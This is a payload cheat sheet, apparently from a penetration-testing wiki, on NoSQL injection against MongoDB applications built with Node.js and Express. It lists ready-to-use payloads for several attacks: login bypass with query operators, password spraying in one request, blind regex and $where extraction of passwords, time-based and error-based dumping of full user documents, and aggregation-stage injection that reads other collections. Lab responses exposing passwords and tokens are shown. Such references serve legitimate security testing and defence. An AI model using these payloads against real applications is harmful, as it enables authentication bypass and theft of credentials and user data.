# NoSQL Injection

{% hint style="info" %}
Reproduced in a lab with MongoDB 7.0.48, the official Node.js driver and Express 4. Every payload was sent over HTTP to a small application and the response shown is the real one. Only MongoDB is covered.
{% endhint %}

## Operator injection

The application puts request values straight into the filter: `users.findOne({username: req.body.username, password: req.body.password})`.

### Authentication bypass

```javascript
//JSON body
{"username":"admin","password":{"$ne":null}}
{"username":"admin","password":{"$gt":""}}
{"username":"admin","password":{"$regex":".*"}}
{"username":"admin","password":{"$exists":true}}
{"username":"admin","password":{"$not":{"$eq":"x"}}}

//Unknown username: first user of the collection
{"username":{"$ne":null},"password":{"$ne":null}}

//Skip users you do not want
{"username":{"$nin":["bob"]},"password":{"$ne":null}}

//Password spraying in a single request
{"username":"admin","password":{"$in":["Winter2026","admin123","S3cretAdm1n!"]}}
```

```bash
#Form body or query string (Express parses brackets into objects)
username=admin&password[$ne]=x
username=admin&password[$gt]=
username=admin&password[$regex]=.*
```

Did **not** work: `$where` inside a field (`"password":{"$where":"1"}`), MongoDB answers `$where cannot be applied to a field`.

### Blind data extraction with $regex

The login result is the oracle (true or false).

```javascript
//Length
{"username":"admin","password":{"$regex":"^.{12}$"}}

//Character by character
{"username":"admin","password":{"$regex":"^S"}}
{"username":"admin","password":{"$regex":"^S3"}}
```

## $where injection

The application builds a JavaScript string: `` {$where: `this.username == '${input}'`} ``.

```javascript
//Always true
x' || '1'=='1
x'; return true; var a='

//Blind extraction of another field
admin' && this.password[0]=='S' || 'a'=='b
admin' && this.password.match(/^S3/) || 'a'=='b

//Time based. The delay is multiplied by the number of documents scanned (3s x 2 documents = 6s in the lab)
admin'; sleep(3000); var a='
```

### Error-based: dump the whole document in one request

If the application returns the database error message, throw the data.

```javascript
//Full document
'; throw new Error(JSON.stringify(this)); var a='
//Response: Executor error during find command :: caused by :: Error: {"_id":{"$oid":"..."},"username":"admin","password":"S3cretAdm1n!","role":"admin","token":"tok_9f8a"}

//Field names only
'; throw Object.keys(this).join(','); var a='
//Response: ... uncaught exception: _id,username,password,role,token
```

## Controlled filter object

When the whole filter comes from the request (search and export endpoints), fields that are not returned can still be queried.

```javascript
{"filter":{"$where":"this.password.length>8"}}
{"filter":{"$expr":{"$gt":[{"$strLenCP":"$password"},8]}}}
{"filter":{"password":{"$regex":"^S"}}}
```

## Aggregation stage injection

When stages can be added to a pipeline, restrictions set by earlier stages (for example `{$match: {role: 'user'}}`) are bypassed by reading the collection again.

```javascript
//Every document of any collection in the same database, attached to each result
{"$lookup":{"from":"users","pipeline":[],"as":"leak"}}

//Append the documents of another collection to the results
{"$unionWith":{"coll":"users","pipeline":[{"$addFields":{"leak":"$password"}}]}}

//Copy a hidden field into a field that the final projection returns
{"$addFields":{"leak":"$password"}}
```
